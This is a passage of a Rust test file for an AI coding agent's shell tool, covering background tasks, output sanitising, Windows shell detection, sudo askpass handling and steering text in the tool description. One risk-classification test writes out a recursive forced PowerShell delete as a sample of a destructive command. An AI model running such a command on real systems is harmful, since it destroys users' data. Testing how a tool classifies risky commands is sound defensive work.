        assert!(
            duplicate_res.content.contains("already running"),
            "error was: {:?}",
            duplicate_res.content
        );

        // Kill the task using kill_by_pid
        assert!(
            runtime.kill_by_pid(task_pid),
            "kill_by_pid must return true"
        );

        // Wait a small moment for unregister
        tokio::time::sleep(std::time::Duration::from_millis(600)).await;
        let active_after = runtime.active_background_tasks();
        assert!(
            !active_after.iter().any(|t| t.pid == task_pid),
            "killed task must be removed from active tasks"
        );
        // Log file is preserved for diagnostics after process exit, not immediately deleted
        assert!(
            log_path.exists(),
            "log file must be preserved for diagnostics after process exit"
        );
        let _ = tokio::fs::remove_file(&log_path).await;
    }

    #[tokio::test]
    async fn run_command_background_turn_cancel_after_spawn_returns_success() {
        use crate::tools::bash_runtime::BashRuntimeState;
        let runtime = Arc::new(BashRuntimeState::new());
        let tool = BashTool::with_runtime_state(Arc::clone(&runtime));
        let dir = tempfile::tempdir().unwrap();
        let cancel = tokio_util::sync::CancellationToken::new();
        let ctx = ToolContext {
            working_dir: dir.path().to_path_buf(),
            cancel: cancel.clone(),
            progress: jeikcode_kernel::tool::ProgressSink::noop(),
            requester: None,
        };
        let cmd = if cfg!(target_os = "windows") {
            "powershell -Command Start-Sleep -Seconds 10"
        } else {
            "sleep 10"
        };
        let args = serde_json::json!({
            "command": cmd,
            "run_mode": "service"
        })
        .to_string();

        // Simulate a steer/stop arriving during the startup observation window,
        // after the detached child already exists.
        let cancel_after_spawn = cancel.clone();
        tokio::spawn(async move {
            tokio::time::sleep(std::time::Duration::from_millis(500)).await;
            cancel_after_spawn.cancel();
        });

        let res =
            tokio::time::timeout(std::time::Duration::from_secs(3), tool.execute(&args, &ctx))
                .await
                .expect("cancel must end the startup observation, not hang the tool");
        assert!(
            !res.is_error,
            "a process that already spawned must not become side-effects-unknown: {}",
            res.content
        );
        assert!(
            res.content.contains("[Service running in background]")
                && res.content.contains("remains detached"),
            "content: {}",
            res.content
        );

        let active = runtime.active_background_tasks();
        let matched = active.iter().find(|t| t.command == cmd);
        assert!(
            matched.is_some(),
            "cancelled observation must keep the background task registered"
        );
        assert!(runtime.kill_by_pid(matched.unwrap().pid));
        tokio::time::sleep(std::time::Duration::from_millis(300)).await;
    }

    #[test]
    fn resident_service_signatures() {
        assert!(super::looks_like_resident_service(
            "uvicorn app.main:app --host 0.0.0.0 --port 8000"
        ));
        assert!(super::looks_like_resident_service("nginx -g 'daemon off;'"));
        assert!(super::looks_like_resident_service("npm run dev"));
        assert!(super::looks_like_resident_service(
            "npm run dev >> dev.log 2>&1"
        ));
        assert!(super::looks_like_resident_service(
            "uvicorn app.main:app >> server.log 2>&1"
        ));
        assert!(super::looks_like_resident_service("docker compose up"));
        assert!(!super::looks_like_resident_service("docker compose up -d"));
        assert!(super::looks_like_resident_service(
            "python -m http.server 8000"
        ));
        assert!(!super::looks_like_resident_service("docker ps"));
        assert!(!super::looks_like_resident_service("cargo test"));
    }

    #[test]
    fn advertised_name_is_run_command() {
        assert_eq!(BashTool.name(), "run_command");
        assert!(BashTool.aliases().contains(&"bash"));
        let desc = shell_tool_description(false, false, false);
        assert!(
            desc.contains("Run a shell command"),
            "schema must advertise shell scope: {desc}"
        );
        assert!(
            desc.contains("Prefer dedicated tools for file operations"),
            "schema must steer file operations to dedicated tools: {desc}"
        );
        assert!(
            !desc.contains("read_file"),
            "schema must not advertise purged/legacy tool names: {desc}"
        );
        assert!(
            !desc.contains("not available in this shell tool"),
            "must not claim file tools are unavailable: {desc}"
        );
    }

    #[test]
    fn bash_schema_has_no_timeout_argument() {
        let schema = BashTool.parameters_schema().to_string();
        assert!(
            !schema.contains("\"timeout\""),
            "bash schema must not expose a timeout argument: {schema}"
        );
        assert!(
            schema.contains("powershell"),
            "schema must expose the native PowerShell mode: {schema}"
        );
        assert_eq!(
            schema.contains("\"cmd\""),
            cfg!(windows),
            "cmd mode must be advertised only on Windows: {schema}"
        );
        let desc = shell_tool_description(cfg!(target_os = "windows"), true, false);
        if cfg!(windows) {
            assert!(
                desc.contains("LiteralPath") && desc.contains("share$"),
                "tool description must expose UNC guidance on Windows: {desc}"
            );
        }
        assert!(
            !desc.contains("bash_timeout_add") && !desc.contains("max_timeout_secs"),
            "tool description must not advertise timeout args or the removed promotion tail: {desc}"
        );
        assert!(
            !desc.contains("inspect logs with `read`"),
            "tool description must not advertise read-log polling: {desc}"
        );
        assert!(
            desc.contains("--no-pager") && desc.contains("no keyboard"),
            "tool description must warn against pagers/follow: {desc}"
        );
    }

    #[test]
    fn powershell_encoded_command_round_trips_unc_and_special_characters() {
        let script = r#"Get-ChildItem -LiteralPath '\\192.168.5.50\erp code$'"#;
        let encoded = powershell_encoded_command(script);
        let bytes = base64::engine::general_purpose::STANDARD
            .decode(encoded)
            .expect("valid base64");
        assert_eq!(bytes.len() % 2, 0);
        let utf16: Vec<u16> = bytes
            .chunks_exact(2)
            .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
            .collect();
        assert_eq!(String::from_utf16(&utf16).unwrap(), script);
    }

    #[test]
    fn native_powershell_mode_keeps_destructive_classification_and_grant_scope() {
        let destructive = json!({
            "command": "Remove-Item -LiteralPath 'C:\\\\important' -Recurse -Force",
            "shell": "powershell"
        })
        .to_string();
        assert_eq!(BashTool.risk(&destructive), RiskLevel::Risky);
        assert!(BashTool
            .always_grant_scope(&destructive)
            .starts_with("powershell:"));
        assert!(!BashTool.parallel_safe(&destructive));

        let write = json!({
            "command": "Set-Content -LiteralPath 'C:\\\\important.txt' -Value changed",
            "shell": "powershell"
        })
        .to_string();
        assert_eq!(BashTool.risk(&write), RiskLevel::Risky);
    }

    #[cfg(windows)]
    #[tokio::test]
    async fn native_powershell_mode_preserves_literal_windows_path() {
        // This integration test asserts the foreground result path; on a loaded
        // Windows CI runner a cold `powershell.exe` start can exceed the 20s
        // promotion gate and turn the result into a background notice. Raise
        // the thread-local gate for this test so it exercises the same code
        // path deterministically.
        let _promote = TestPromoteGuard::set(300);
        let project = tempfile::tempdir().unwrap();
        let share = project.path().join("erp code$");
        std::fs::create_dir(&share).unwrap();
        std::fs::write(share.join("visible.txt"), b"ok").unwrap();
        let literal = share.to_string_lossy().replace('\'', "''");
        let args = json!({
            "command": format!(
                "Get-ChildItem -LiteralPath '{}' | Select-Object -ExpandProperty Name",
                literal
            ),
            "shell": "powershell",
            "timeout": 30
        })
        .to_string();

        let result = BashTool.execute(&args, &ctx(project.path())).await;
        assert!(!result.is_error, "{}", result.content);
        assert!(result.content.contains("visible.txt"), "{}", result.content);
    }

    #[cfg(windows)]
    #[tokio::test]
    async fn native_cmd_mode_bypasses_git_bash() {
        let project = tempfile::tempdir().unwrap();
        let args = json!({
            "command": "if defined OS (echo %OS%) else (exit /b 7)",
            "shell": "cmd"
        })
        .to_string();
        let result = BashTool.execute(&args, &ctx(project.path())).await;
        assert!(!result.is_error, "{}", result.content);
        assert!(result.content.contains("Windows_NT"), "{}", result.content);
    }

    #[test]
    fn sanitize_strips_ansi_colour_codes() {
        // SGR colour/style codes (`ESC [ … m`) must be removed, leaving plain text.
        assert_eq!(
            sanitize_terminal_output("\x1b[32m[PASSED]\x1b[0m done"),
            "[PASSED] done"
        );
        assert_eq!(
            sanitize_terminal_output("\x1b[1;31merror\x1b[39m: boom"),
            "error: boom"
        );
    }

    #[test]
    fn sanitize_collapses_carriage_return_progress_lines() {
        // A `\r` progress rewrite keeps only what the terminal would finally show.
        assert_eq!(
            sanitize_terminal_output("Downloading...\rDownloading 100%"),
            "Downloading 100%"
        );
        // Trailing \r must be preserved as newline so sequential progress stages do not concatenate
        assert_eq!(
            sanitize_terminal_output("Downloading 100%\r"),
            "Downloading 100%\n"
        );
        assert_eq!(
            sanitize_terminal_output("Collecting A (38 kB)\r"),
            "Collecting A (38 kB)\n"
        );
    }

    #[test]
    fn sanitize_cleans_powershell_clixml_noise_and_extracts_errors() {
        // Pure progress / information noise without real error must be silenced completely
        let noise = "#< CLIXML\r\n<Objs Version=\"1.1.0.1\"><Obj S=\"progress\"><PR N=\"Record\"><AV>正在使用模块...</AV></PR></Obj></Objs>";
        assert_eq!(sanitize_terminal_output(noise), "");

        // Real PowerShell error in CLIXML must be extracted cleanly without XML tags
        let err = "#< CLIXML\r\n<Objs Version=\"1.1.0.1\"><S S=\"Error\">Cannot find file_x000D__x000A_At line:1</S></Objs>";
        assert_eq!(sanitize_terminal_output(err), "Cannot find file\nAt line:1");
    }

    #[test]
    fn sanitize_handles_mixed_csi_cr_and_erase() {
        // CSI erase-line (`\x1b[K`) + CSI cursor-up (`\x1b[A`) + `\r` rewrite together.
        assert_eq!(
            sanitize_terminal_output("remote: Checking\x1b[K\r\x1b[A[PASSED]"),
            "[PASSED]"
        );
    }

    #[test]
    fn sanitize_leaves_plain_text_and_tabs_untouched() {
        assert_eq!(sanitize_terminal_output("a\tb\nc"), "a\tb\nc");
        assert_eq!(sanitize_terminal_output(""), "");
    }

    #[test]
    fn sanitize_strips_8bit_c1_csi() {
        // 8-bit C1 CSI introducer U+009B (encoded 0xC2 0x9B) + SGR must be stripped,
        // including its payload — the trailing control filter alone would leave "31m".
        assert_eq!(
            sanitize_terminal_output("\u{9b}31mRED\u{9b}0m done"),
            "RED done"
        );
    }

    #[test]
    fn sanitize_strips_dcs_and_other_string_sequences() {
        // 7-bit DCS: ESC P ... ST(ESC \) — v1 leaked the payload; now fully dropped.
        assert_eq!(
            sanitize_terminal_output("\x1bP1;2|payload\x1b\\visible"),
            "visible"
        );
        // 7-bit APC: ESC _ ... BEL terminator.
        assert_eq!(
            sanitize_terminal_output("\x1b_progress\x07visible"),
            "visible"
        );
        // 8-bit C1 DCS (U+0090) terminated by 8-bit C1 ST (U+009C).
        assert_eq!(
            sanitize_terminal_output("\u{90}data\u{9c}visible"),
            "visible"
        );
        // OSC (7-bit) still works via the shared string consumer (BEL-terminated).
        assert_eq!(
            sanitize_terminal_output("\x1b]0;window title\x07text"),
            "text"
        );
    }

    // End-to-end: format_output must actually run the sanitizer, so a command that
    // emits colour codes never leaks escape sequences into the tool result (model
    // context). Guards against someone dropping the sanitize call from format_output.
    #[tokio::test]
    async fn colour_output_is_stripped_end_to_end() {
        let d = tempfile::tempdir().unwrap();
        let r = BashTool
            .execute(
                r#"{"command":"printf '\\033[31mRED\\033[0m\\n'"}"#,
                &ctx(d.path()),
            )
            .await;
        assert!(!r.is_error, "{}", r.content);
        assert!(r.content.contains("RED"), "content: {:?}", r.content);
        assert!(
            !r.content.contains('\x1b'),
            "escape leaked into result: {:?}",
            r.content
        );
    }

    #[test]
    fn wsl_launcher_excluded_git_bash_and_msys_allowed() {
        use std::path::Path;
        // WSL launcher (System32 / SysWOW64 / Sysnative) — must be rejected.
        assert!(is_wsl_launcher(Path::new(r"C:\Windows\System32\bash.exe")));
        assert!(is_wsl_launcher(Path::new(r"C:\Windows\SysWOW64\bash.exe")));
        assert!(is_wsl_launcher(Path::new(r"C:\Windows\Sysnative\bash.exe")));
        // App-execution-alias: Win10/11 exposes WSL's `bash` as a 0-byte reparse stub
        // under `%LOCALAPPDATA%\Microsoft\WindowsApps\bash.exe`. `where bash` often returns
        // THIS first (WindowsApps is on the user PATH ahead of System32), it `is_file()`,
        // and it launches WSL — so it MUST be rejected too. Installing Docker Desktop
        // (WSL2 backend) enables the alias; if WSL has no working distro, `bash -c` fails.
        assert!(is_wsl_launcher(Path::new(
            r"C:\Users\me\AppData\Local\Microsoft\WindowsApps\bash.exe"
        )));
        // Git Bash / MSYS2 are real shells we CAN use — must NOT be rejected.
        assert!(!is_wsl_launcher(Path::new(
            r"C:\Program Files\Git\bin\bash.exe"
        )));
        assert!(!is_wsl_launcher(Path::new(r"C:\msys64\usr\bin\bash.exe")));
    }

    #[test]
    fn bash_derived_from_git_exe_on_any_drive() {
        use std::path::{Path, PathBuf};
        // Forward slashes so `Path` treats them as separators on the (non-Windows) test host;
        // on real Windows the `where git` input uses backslashes, handled natively.
        // git.exe in `<root>/cmd` (Git for Windows default layout).
        assert_eq!(
            bash_beside_git(Path::new("D:/program/git/cmd/git.exe")),
            Some(PathBuf::from("D:/program/git/bin/bash.exe")),
        );
        // git.exe in `<root>/bin` (alternate layout) → same `bin/bash.exe`.
        assert_eq!(
            bash_beside_git(Path::new("D:/program/git/bin/git.exe")),
            Some(PathBuf::from("D:/program/git/bin/bash.exe")),
        );
        // Too shallow (no grandparent) → None, not a panic.
        assert_eq!(bash_beside_git(Path::new("git.exe")), None);
    }

    #[test]
    fn parse_reg_install_path_extracts_path_with_spaces() {
        let out = "\r\nHKEY_LOCAL_MACHINE\\SOFTWARE\\GitForWindows\r\n    InstallPath    REG_SZ    D:\\program\\git\r\n";
        assert_eq!(parse_reg_install_path(out), Some(r"D:\program\git"));
        // Path containing a space survives (everything after REG_SZ is taken).
        let spaced = "    InstallPath    REG_SZ    D:\\my apps\\Git\r\n";
        assert_eq!(parse_reg_install_path(spaced), Some(r"D:\my apps\Git"));
        // No value line → None.
        assert_eq!(parse_reg_install_path("ERROR: key not found\r\n"), None);
    }

    #[test]
    fn parse_args_ignores_description_and_keeps_annotations() {
        // `description` is no longer a command fallback.
        let raw = r#"{"description": "Run: git diff"}"#;
        let a = parse_args(raw).expect("parse ok");
        assert!(a.command.is_empty());

        let annotated = r#"{"command":"cargo check","summary":"确认编译能过"}"#;
        let a = parse_args(annotated).expect("parse ok");
        assert_eq!(a.command, "cargo check");

        // Compatibility aliases accepted by the backend (schema stays canonical).
        for raw in [
            r#"{"CommandLine":"cargo check"}"#,
            r#"{"commandline":"cargo check"}"#,
            r#"{"Command":"cargo check"}"#,
        ] {
            let a = parse_args(raw).expect("alias parse ok");
            assert_eq!(a.command, "cargo check");
        }
    }

    #[test]
    fn run_command_schema_advertises_optional_summary() {
        let schema = BashTool.parameters_schema();
        let props = &schema["properties"];
        assert_eq!(
            props["summary"]["description"],
            "One sentence in the language used by the user, describing the purpose of running this command."
        );
        assert!(props.get("task_progress").is_none());
        assert!(props.get("description").is_none());
        let required = schema["required"].as_array().expect("required array");
        assert_eq!(required, &vec![serde_json::json!("command")]);
    }

    #[test]
    fn unsupported_construct_flags_real_bashisms() {
        assert!(unsupported_bash_construct("echo $(date)").is_some());
        assert!(unsupported_bash_construct("cat <<< hi").is_some());
        assert!(unsupported_bash_construct("wc -l < <(ls)").is_some());
        assert!(unsupported_bash_construct("tee >(cat)").is_some());
    }

    #[test]
    fn unsupported_construct_no_false_positive_on_valid_cmd() {
        // All RUN fine under cmd.exe — the over-broad pre-fix guard wrongly blocked these.
        assert!(unsupported_bash_construct(r#"echo "price is $5""#).is_none()); // bare $
        assert!(unsupported_bash_construct("git commit -m \"use `x`\"").is_none()); // backtick
        assert!(unsupported_bash_construct(r#"python -c "print(1<<4)""#).is_none()); // << bit-shift
        assert!(unsupported_bash_construct("dir && echo ok").is_none()); // && chain
    }
    use tokio_util::sync::CancellationToken;

    fn ctx(dir: &std::path::Path) -> ToolContext {
        ToolContext {
            working_dir: dir.to_path_buf(),
            cancel: CancellationToken::new(),
            progress: jeikcode_kernel::tool::ProgressSink::noop(),
            requester: None,
        }
    }
    fn risk_of(cmd: &str) -> RiskLevel {
        BashTool.risk(&serde_json::json!({ "command": cmd }).to_string())
    }

    #[tokio::test]
    #[cfg(unix)]
    async fn execute_preserves_utf8_paths_when_parent_locale_is_c() {
        let d = tempfile::tempdir().unwrap();
        let command = r#"
            mkdir -p "产品需求/流水线/帮助文档"
            printf 'line\n' > "产品需求/流水线/帮助文档/GitCode-Action-官网文档.md"
            wc -l "产品需求/流水线/帮助文档/GitCode-Action-官网文档.md"
        "#;
        let _guard = crate::process_utils::EnvVarGuard::new(&["LC_ALL", "LANG", "LC_CTYPE"]);
        std::env::set_var("LC_ALL", "C");
        std::env::set_var("LANG", "C");
        std::env::set_var("LC_CTYPE", "C");

        let result = BashTool
            .execute(
                &serde_json::json!({ "command": command }).to_string(),
                &ctx(d.path()),
            )
            .await;

        assert!(
            result
                .content
                .contains("产品需求/流水线/帮助文档/GitCode-Action-官网文档.md"),
            "content was: {:?}",
            result.content
        );
    }

    // macOS sudo (and some Linux configs) does NOT auto-use SUDO_ASKPASS just because
    // there is no tty — it needs an explicit `-A`. When the askpass helper is active we
    // rewrite `sudo` command words to `sudo -A` so a plain `sudo` pops our password modal.
    #[cfg(unix)]
    #[test]
    fn rewrite_sudo_inserts_dash_a_only_when_appropriate() {
        // bare sudo in command position → gets -A
        assert_eq!(
            rewrite_sudo_for_askpass("sudo find / -name x"),
            "sudo -A find / -name x"
        );
        // already has -A → unchanged
        assert_eq!(rewrite_sudo_for_askpass("sudo -A find /"), "sudo -A find /");
        // -n (non-interactive: explicit no-prompt) → MUST NOT add -A
        assert_eq!(rewrite_sudo_for_askpass("sudo -n true"), "sudo -n true");
        // -S (read password from stdin) → unchanged
        assert_eq!(
            rewrite_sudo_for_askpass("sudo -S cat /etc/x"),
            "sudo -S cat /etc/x"
        );
        // `sudo` as an argument, not a command → unchanged
        assert_eq!(rewrite_sudo_for_askpass("echo sudo here"), "echo sudo here");
        // after `&&` → command position → rewritten
        assert_eq!(
            rewrite_sudo_for_askpass("cd /x && sudo make install"),
            "cd /x && sudo -A make install"
        );
        // in a pipe → command position → rewritten
        assert_eq!(
            rewrite_sudo_for_askpass("ls | sudo tee f"),
            "ls | sudo -A tee f"
        );
        // `sudo` inside quotes → not a command → unchanged
        assert_eq!(
            rewrite_sudo_for_askpass("grep 'sudo' file"),
            "grep 'sudo' file"
        );
        // other leading flags → -A inserted right after sudo
        assert_eq!(
            rewrite_sudo_for_askpass("sudo -E find /"),
            "sudo -A -E find /"
        );
        // -u takes an arg (root); the command `find` follows → -A inserted, arg not mistaken
        assert_eq!(
            rewrite_sudo_for_askpass("sudo -u root find /"),
            "sudo -A -u root find /"
        );
        // -u root then -n → non-interactive present → unchanged
        assert_eq!(
            rewrite_sudo_for_askpass("sudo -u root -n true"),
            "sudo -u root -n true"
        );
        // two sudo segments → both rewritten
        assert_eq!(
            rewrite_sudo_for_askpass("sudo a; sudo b"),
            "sudo -A a; sudo -A b"
        );
        // no sudo at all → unchanged
        assert_eq!(rewrite_sudo_for_askpass("find / -name x"), "find / -name x");
    }

    #[tokio::test(flavor = "current_thread")]
    async fn redirected_silent_command_reports_redirect_and_heartbeat() {
        let _hb = TestHeartbeatGuard::set_ms(20);
        let d = tempfile::tempdir().unwrap();
        let seen = Arc::new(Mutex::new(String::new()));
        let seen_sink = Arc::clone(&seen);
        let mut cx = ctx(d.path());
        cx.progress = ProgressSink::new(Arc::new(move |message| {
            seen_sink
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .push_str(&message);
        }));

        let log = d
            .path()
            .join("probe.log")
            .to_string_lossy()
            .replace('\\', "/");
        // Both streams leave the pipe for the file AND the process stays silent long
        // enough for a couple of heartbeat ticks.
        // Use real shell quotes (a raw `\"` is a literal backslash + quote on
        // POSIX, so bash would look for a filename that includes the quotes).
        let command = format!(r#"sleep 0.12 > "{log}" 2>&1; echo done >> "{log}""#);
        let args = serde_json::json!({ "command": command }).to_string();
        let started = Instant::now();
        let r = BashTool.execute(&args, &cx).await;

        assert!(!r.is_error, "{}", r.content);
        assert!(
            started.elapsed() < Duration::from_secs(10),
            "a silent redirected command must still finish promptly"
        );
        let progress = seen.lock().unwrap_or_else(|e| e.into_inner()).clone();
        assert!(
            progress.contains("stdout is redirected") && progress.contains("probe.log"),
            "redirect note missing: {progress}"
        );
        assert!(
            progress.contains("still running"),
            "silent liveness heartbeat missing: {progress}"
        );
    }

    #[test]
    fn output_redirect_target_detects_stdout_file() {
        assert_eq!(
            output_redirect_target(
                r#"cd webui && npm run typecheck > "$TMPDIR/webui-typecheck.log" 2>&1; echo EXIT=$?"#
            )
            .as_deref(),
            Some("$TMPDIR/webui-typecheck.log")
        );
        assert_eq!(
            output_redirect_target("cargo test >> build.log").as_deref(),
            Some("build.log")
        );
        assert_eq!(
            output_redirect_target("make &> all.log").as_deref(),
            Some("all.log")
        );
        assert_eq!(
            output_redirect_target("foo 1>out.txt").as_deref(),
            Some("out.txt")
        );
    }

    #[test]
    fn output_redirect_target_ignores_dups_null_and_stderr_only() {
        // fd dups keep stdout on the pipe.
        assert_eq!(output_redirect_target("cmd >&2"), None);
        assert_eq!(output_redirect_target("cmd 2>&1"), None);
        assert_eq!(output_redirect_target("cmd >&- 2>/dev/null"), None);
        // Discard targets are not files worth inspecting.
        assert_eq!(output_redirect_target("cmd >/dev/null 2>&1"), None);
        assert_eq!(output_redirect_target("cmd > nul"), None);
        assert_eq!(output_redirect_target("cmd 2>NUL"), None);
        // stderr-only redirect leaves stdout streaming.
        assert_eq!(output_redirect_target("cmd 2> err.log"), None);
        // A `>` inside quotes is data, not a redirect.
        assert_eq!(output_redirect_target("echo 'a > b'"), None);
        assert_eq!(output_redirect_target(r#"echo "a > b""#), None);
        assert_eq!(output_redirect_target("echo no-redirect"), None);
    }

    // On Windows the `bash` tool routes through Git Bash / MSYS2, where the cmd.exe
    // idiom `> nul` (a reflex models emit to discard output) does NOT hit the null
    // device — `nul` is a plain relative filename, so bash creates a REAL file named
    // `nul` in the cwd. MSYS2 opens via NT-native paths, bypassing Win32's reserved-name
    // guard, so the file is real and undeletable via Explorer / `del nul`. We rewrite the
    // redirect target to `/dev/null` (the model's actual intent) so nothing hits disk.
    #[test]
    fn rewrite_nul_redirect_targets_only() {
        // Bare `> nul` (with and without space) → /dev/null.
        assert_eq!(rewrite_nul_redirect("echo hi > nul"), "echo hi > /dev/null");
        assert_eq!(rewrite_nul_redirect("echo hi >nul"), "echo hi >/dev/null");
        // fd-prefixed and combined forms.
        assert_eq!(rewrite_nul_redirect("foo 2> nul"), "foo 2> /dev/null");
        assert_eq!(rewrite_nul_redirect("foo 2>nul"), "foo 2>/dev/null");
        assert_eq!(rewrite_nul_redirect("foo &> nul"), "foo &> /dev/null");
        assert_eq!(rewrite_nul_redirect("foo >> nul"), "foo >> /dev/null");
        assert_eq!(rewrite_nul_redirect("foo 2>>nul"), "foo 2>>/dev/null");
        // Case-insensitive (NUL / Nul).
        assert_eq!(rewrite_nul_redirect("foo > NUL"), "foo > /dev/null");
        assert_eq!(rewrite_nul_redirect("foo >Nul"), "foo >/dev/null");
        // The common `cmd > nul 2>&1` — only the nul target is touched; `2>&1` intact.
        assert_eq!(
            rewrite_nul_redirect("cmd > nul 2>&1"),
            "cmd > /dev/null 2>&1"
        );
        // Trailing separators are boundaries.
        assert_eq!(rewrite_nul_redirect("a > nul; b"), "a > /dev/null; b");
        assert_eq!(rewrite_nul_redirect("a > nul|b"), "a > /dev/null|b");
        // `nul` as an argument, not a redirect target → UNTOUCHED.
        assert_eq!(rewrite_nul_redirect("echo nul"), "echo nul");
        assert_eq!(rewrite_nul_redirect("grep nul file"), "grep nul file");
        // `nul` with a suffix is a different file → not a bare device name → untouched.
        assert_eq!(rewrite_nul_redirect("cat > nul.txt"), "cat > nul.txt");
        assert_eq!(rewrite_nul_redirect("cat > nully"), "cat > nully");
        // Inside quotes the target is literal / user-intended → untouched.
        assert_eq!(rewrite_nul_redirect("echo 'a > nul'"), "echo 'a > nul'");
        assert_eq!(
            rewrite_nul_redirect(r#"echo "a > nul""#),
            r#"echo "a > nul""#
        );
        // A real target that merely follows a redirect is untouched (not nul).
        assert_eq!(rewrite_nul_redirect("foo > out.log"), "foo > out.log");
        // No redirect at all → borrowed, no allocation.
        assert!(matches!(
            rewrite_nul_redirect("ls -la"),
            std::borrow::Cow::Borrowed(_)
        ));
        // Multibyte content survives the byte-level scan.
        assert_eq!(
            rewrite_nul_redirect("echo 你好 > nul"),
            "echo 你好 > /dev/null"
        );
        // Heredoc present → bail entirely: a `> nul` in the body may be verbatim content the
        // model is writing (e.g. a .bat where `nul` is the real cmd.exe device). Must NOT be
        // mutated — a possible stray file beats silently corrupting written content.
        let heredoc = "cat > build.bat <<'EOF'\ncl a.c > nul\nEOF";
        assert_eq!(rewrite_nul_redirect(heredoc), heredoc);
    }

    // On Windows the description must explicitly tell the model it runs via
    // cmd.exe (not bash) and steer it away from bash-only syntax — otherwise the
    // model follows the `bash` tool name and emits heredocs / $(...) / single-quote
    // quoting that cmd.exe can't parse, then thrashes into temp-file workarounds.
    #[test]
    fn windows_description_steers_to_cmd_not_bash() {
        let win = shell_tool_description(true, false, false);
        assert!(win.contains("cmd.exe"), "windows desc must name cmd.exe");
        let lc = win.to_lowercase();
        assert!(
            lc.contains("not bash"),
            "windows desc must say it is not bash"
        );
        assert!(
            lc.contains("heredoc"),
            "windows desc must warn off heredocs"
        );
        assert!(
            win.contains("$("),
            "windows desc must warn off command substitution"
        );

        let unix = shell_tool_description(false, false, false);
        assert!(
            !unix.contains("cmd.exe"),
            "unix desc must not mention cmd.exe"
        );
    }

    // The reported Windows pain: the model thrashes across cmd / pwsh / git-bash
    // (`pwsh -Command`, `cmd //c`, `dir`) and mishandles spaced paths
    // (`if exist "C:\Program Files"` wrongly reported as not existing). The
    // description must (a) pin a single shell, (b) demand quoting spaced paths,
    // and (c) steer file ops to the native read/grep/glob tools.
    #[test]
    fn windows_description_discourages_shell_mixing_and_steers_to_native_tools() {
        let win = shell_tool_description(true, false, false);
        let lc = win.to_lowercase();
        // Don't switch shells: cmd.exe only, no PowerShell, no git-bash `cmd //c`.
        assert!(
            lc.contains("powershell") || lc.contains("pwsh"),
            "must warn off PowerShell: {win}"
        );
        assert!(
            win.contains("//c"),
            "must warn off git-bash `cmd //c`: {win}"
        );
        // Quote paths containing spaces.
        assert!(
            win.contains(r#""C:\Program Files""#),
            "must show quoting a spaced path: {win}"
        );
        // The unix description stays lean (no Windows shell noise).
        let unix = shell_tool_description(false, false, false);
        assert!(
            !unix.contains("PowerShell") && !unix.contains("//c"),
            "unix desc unchanged: {unix}"
        );
    }

    // THE FIX: when a POSIX bash (Git Bash / MSYS2) is actually present, `build_command`
    // routes the command through `bash -c` — so the description must tell the model the
    // TRUTH (it's bash), not the old hard-coded "cmd.exe" lie. Otherwise the model, told
    // cmd.exe, emits `dir C:\Windows` / `%VAR%` / `type` which then run in bash and break.
    #[test]
    fn windows_with_bash_present_tells_model_bash_not_cmd() {
        let d = shell_tool_description(true, true, false);
        let lc = d.to_lowercase();
        // Must NOT claim cmd.exe / demand cmd-only syntax when bash is what runs.
        assert!(
            !lc.contains("run via cmd.exe") && !lc.contains("use cmd.exe syntax"),
            "must not tell the model cmd.exe when a POSIX bash actually runs: {d}"
        );
        // Must name the real shell and permit bash syntax.
        assert!(
            lc.contains("git bash") || lc.contains("posix bash"),
            "must name the real shell (Git Bash / POSIX bash): {d}"
        );
        assert!(
            lc.contains("bash syntax") || lc.contains("bash-c") || lc.contains("bash -c"),
            "must tell the model bash syntax is fine: {d}"
        );
        // Must warn about Windows path backslashes (bash treats `\\` as escape) and steer
        // to forward-slash / POSIX form — the concrete thing that breaks `dir C:\\Windows`.
        assert!(
            lc.contains("forward slash") || lc.contains("/c/") || lc.contains("c:/"),
            "must steer to forward-slash / POSIX paths: {d}"
        );
        // Base shell scope and dedicated-tools steering still present.
        assert!(
            d.contains("Run a shell command")
                && d.contains("Prefer dedicated tools for file operations"),
            "base scope and dedicated-tools steering retained: {d}"
        );
        // Must steer output-discard to /dev/null, NOT `nul`: under Git Bash `> nul`
        // creates a stray, undeletable file (we also rewrite it defensively).
        assert!(
            lc.contains("/dev/null"),
            "must tell the model to discard via /dev/null: {d}"
        );
        assert!(
            lc.contains("nul"),
            "must warn against the `nul` redirect target: {d}"
        );
        assert!(
            !d.contains("`cat`") && !d.contains("`ls`") && !d.contains("`cp`"),
            "must not steer file operations toward cat/ls/cp in bash description: {d}"
        );
        assert!(
            !lc.contains("&&` is not supported")
                && !lc.contains("chaining commands with `&&` is not supported"),
            "must not ban &&: {d}"
        );
    }

    // With NO bash present, cmd.exe IS what runs — the description must keep the cmd.exe
    // guidance (unchanged from before the fix).
    #[test]
    fn windows_without_bash_keeps_cmd_guidance() {
        let d = shell_tool_description(true, false, false);
        assert!(d.contains("cmd.exe"), "no bash → cmd.exe guidance: {d}");
        assert!(
            d.contains("$("),
            "cmd guidance warns off command substitution: {d}"
        );
    }

    // The system-prompt `Shell:` line must report the same shell the tool uses.
    #[test]
    fn windows_shell_label_matches_actual_shell() {
        assert_eq!(
            windows_shell_label(true),
            "bash",
            "bash present → report bash"
        );
        assert_eq!(
            windows_shell_label(false),
            "cmd.exe",
            "no bash → report cmd.exe"
        );
    }

    // Previously the unix description said NOTHING about preferring the dedicated file
    // tools, so on macOS/Linux the only steering lived in the persona — far from the
    // model's tool-choice decision point. Weak models (GLM-5.2) shell out `ls`/`grep`
    // anyway. Mirror opencode: put the "don't shell out for file ops" guidance in the
    // bash tool's OWN description, on EVERY platform — and keep an explicit carve-out so
    // audit-style pipelines (wc/sort/uniq/git log) still legitimately use bash.
    #[test]
    fn unix_description_steers_file_ops_to_native_tools() {
        let unix = shell_tool_description(false, false, false);
        assert!(
            unix.contains("Run a shell command"),
            "unix desc must advertise shell scope: {unix}"
        );
        assert!(
            unix.contains("Prefer dedicated tools for file operations"),
            "unix desc must steer file operations to dedicated tools: {unix}"
        );
        assert!(
            !unix.contains("read_file"),
            "unix desc must not advertise purged/legacy tool names: {unix}"
        );
        assert!(
            unix.contains("For independent steps, issue parallel tool calls"),
            "unix desc must steer independent steps to parallel tool calls: {unix}"
        );
        assert!(
            !unix.contains("cmd.exe"),
            "unix desc must not mention cmd.exe"
        );
    }

    #[test]
    fn askpass_active_advertises_interactive_password_support() {
        // With askpass wired (Unix TUI) the model is told ssh/sudo password
        // prompts work, so it runs them instead of assuming non-interactive.
        let with = shell_tool_description(false, false, true);
        assert!(with.contains("Interactive password prompts ARE supported"));
